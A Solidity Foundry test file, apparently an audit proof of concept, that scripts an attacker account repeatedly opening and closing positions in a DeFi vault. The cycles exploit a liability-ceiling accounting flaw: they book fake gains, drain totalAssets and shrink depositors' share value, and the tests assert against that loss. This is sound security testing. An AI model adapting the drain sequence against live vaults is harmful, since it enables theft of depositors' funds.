// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
import {Test, console2} from "forge-std/Test.sol";
import {IERC20Metadata, IERC20} from "@openzeppelin/contracts/token/ERC20/extensions/IERC20Metadata.sol";
import {RateOracle} from "../../src/RateOracle.sol";
import {ParityBook, IRenderer} from "../../src/ParityBook.sol";
import {ParityVault} from "../../src/ParityVault.sol";
import {PositionRenderer} from "../../src/PositionRenderer.sol";
import {ILendingPool} from "../../src/interfaces/ILendingPool.sol";
import {TestPool, TestStable} from "../../src/testnet/TestPool.sol";

/// Liabilities stop at the SUM of ceilings, so once one position is above its OWN ceiling, opening another of the same kind
/// raises liabilities by the hidden excess and closing it books that as a "gain". Repeating it drains totalAssets.
contract MadeUpGains is Test {
    TestPool lender; TestStable usd; RateOracle oracle; ParityBook book; ParityVault vault; address aTok;
    address lp = makeAddr("lp"); address alice = makeAddr("alice"); address bob = makeAddr("bob"); address carol = makeAddr("carol"); address eve = makeAddr("eve");
    address gov = makeAddr("gov");
    uint256 supplyX; uint256 borrowX;
    ParityBook.Kind constant LOCK = ParityBook.Kind.LOCK;
    ParityBook.Kind constant EARN = ParityBook.Kind.EARN;
    ParityBook.Kind constant CAP = ParityBook.Kind.CAP;
    uint256 constant MAX = type(uint256).max;

    function P() internal pure returns (ParityBook.Params memory) {
        return ParityBook.Params({width: 0.1e18, feeRate: 0.002e18, feeShare: 0.5e18, vol: 0.08e18, ceiling: 0.2e18, maxUtil: 0.4e18,
            maxEarn: 0.045e18, minBorrow: 0.06e18, maxLock: 500_000e6, maxDeposit: 250_000e6, maxCap: 500_000e6});
    }
    function mk(ParityBook.Params memory p) internal {
        book = new ParityBook(IERC20Metadata(address(usd)), IERC20(aTok), oracle, 250_000e6, gov, makeAddr("guard"), makeAddr("sink"),
            IRenderer(address(new PositionRenderer())), p);
        vault = book.vault();
        address[5] memory who = [lp, alice, bob, carol, eve];
        for (uint256 i; i < 5; ++i) {
            usd.mint(who[i], 10_000_000e6);
            vm.startPrank(who[i]); usd.approve(address(book), MAX); usd.approve(address(vault), MAX); vm.stopPrank();
        }
    }
    function setUp() public virtual {
        vm.warp(1_798_600_000);
        lender = new TestPool();
        usd = new TestStable("Test USD", "tUSD", address(lender));
        aTok = lender.list(address(usd), 0.04e18, 0.06e18, 0, 0);
        oracle = new RateOracle(lender, 24 hours, 7);
        mk(P());
        oracle.poke(address(usd));
        (supplyX, borrowX) = oracle.current(address(usd));
        _hold(0.04e18, 0.06e18, 9 days);
    }
    function _run(uint256 s, uint256 b, uint256 time) internal {
        ILendingPool.ReserveData memory d = lender.getReserveData(address(usd));
        d.currentLiquidityRate = uint128(s * 1e9);
        d.currentVariableBorrowRate = uint128(b * 1e9);
        vm.mockCall(address(lender), abi.encodeCall(ILendingPool.getReserveData, (address(usd))), abi.encode(d));
        skip(time);
        supplyX += supplyX * s / 1e18 * time / 365 days;
        borrowX += borrowX * b / 1e18 * time / 365 days;
        vm.mockCall(address(lender), abi.encodeCall(ILendingPool.getReserveNormalizedIncome, (address(usd))), abi.encode(supplyX));
        vm.mockCall(address(lender), abi.encodeCall(ILendingPool.getReserveNormalizedVariableDebt, (address(usd))), abi.encode(borrowX));
    }
    function _hold(uint256 s, uint256 b, uint256 time) internal {
        for (uint256 done; done < time;) {
            uint256 step = time - done < 1 hours ? time - done : 1 hours;
            _run(s, b, step); done += step; book.roll();
        }
    }
    function dep(address w, uint256 a) internal returns (uint256 s) { vm.prank(w); s = vault.deposit(a, w, 0); }
    function op(address w, ParityBook.Kind k, uint256 t, uint256 n, uint256 st) internal returns (uint256 id, ParityBook.Quote memory q) {
        vm.prank(w); (id, q) = book.open(k, t, n, st, k == EARN ? 0 : 10e18, MAX, 0, w);
    }


    function _cycle(ParityBook.Kind k, uint256 n, uint256 strike, uint256 times) internal returns (uint256 done) {
        for (; done < times; ++done) {
            vm.prank(eve);
            try book.open(k, 7 days, n, strike, 10e18, MAX, 0, eve) returns (uint256 id, ParityBook.Quote memory) {
                vm.prank(eve); book.close(id, 0);
            } catch { return done; }
        }
    }
    function _report(uint256 before, uint256 shares, uint256 spent, uint256 n) internal view {
        console2.log("cycles / cost to eve                 ", n, spent);
        console2.log("pendingGain / totalAssets            ", vault.pendingGain(), vault.totalAssets());
        console2.log("grossAssets / liabilities            ", vault.grossAssets(), book.liabilities());
        console2.log("alice's shares pay: before / after   ", before, vault.convertToAssets(shares));
    }

    /// One call made while Morpho's spot rate reads 60%, everything in one block.
    function test_afterOnePushedCall() public {
        uint256 l = dep(lp, 150_000e6); uint256 s = dep(alice, 100_000e6);
        _hold(0.04e18, 0.06e18, 30 days); // the deposits are not fresh, whatever a fix asks of fresh deposits
        vm.prank(alice); vault.requestWithdraw(s);
        _hold(0.04e18, 0.06e18, 1 days + 1);
        uint256 before = vault.convertToAssets(s); uint256 cash = usd.balanceOf(eve);
        (uint256 id,) = op(eve, LOCK, 180 days, 500_000e6, 0);
        _run(0.04e18, 0.6e18, 0); // spot only: no time passes, the indexes do not move
        vm.prank(eve);
        try book.open(CAP, 180 days, 100_000e6, 0.15e18, 10e18, MAX, 0, eve) returns (uint256, ParityBook.Quote memory q) {
            console2.log("cap sold: cost / most it can ever pay", q.cost, q.maxPayout);
        } catch {}
        _run(0.04e18, 0.06e18, 0);
        vm.prank(eve); book.close(id, 0);
        uint256 n = _cycle(CAP, 400_000e6, 0.15e18, 150);
        _report(before, s, cash - usd.balanceOf(eve), n);
        uint256 price = vault.convertToAssets(s);
        vm.prank(alice); uint256 got = vault.claimWithdraw(s, 0);
        _hold(0.04e18, 0.06e18, 8 days);
        console2.log("alice claimed / lp's 150,000 a week later", got, vault.convertToAssets(l));
        assertGe(price, before * 99 / 100, "a ready withdrawal lost over 1% though the vault lost nothing");
    }

    /// No push: Morpho simply ran past one lock's ceiling, as in test/audit/CeilingJump.t.sol.
    function test_afterARateAboveOneCeiling() public {
        uint256 s = dep(alice, 100_000e6);
        _hold(0.04e18, 0.06e18, 30 days);
        (, ParityBook.Quote memory q) = op(bob, LOCK, 7 days, 400_000e6, 0);
        op(bob, LOCK, 180 days, 10_000e6, 0);
        _hold(0.3e18, 0.4e18, q.maturity - vm.getBlockTimestamp() - 12 hours);
        uint256 before = vault.convertToAssets(s); uint256 cash = usd.balanceOf(eve);
        uint256 n = _cycle(LOCK, 90_000e6, 0, 60);
        _report(before, s, cash - usd.balanceOf(eve), n);
        assertGe(vault.convertToAssets(s), before * 99 / 100, "share price fell over 1% though the vault lost nothing");
    }
}
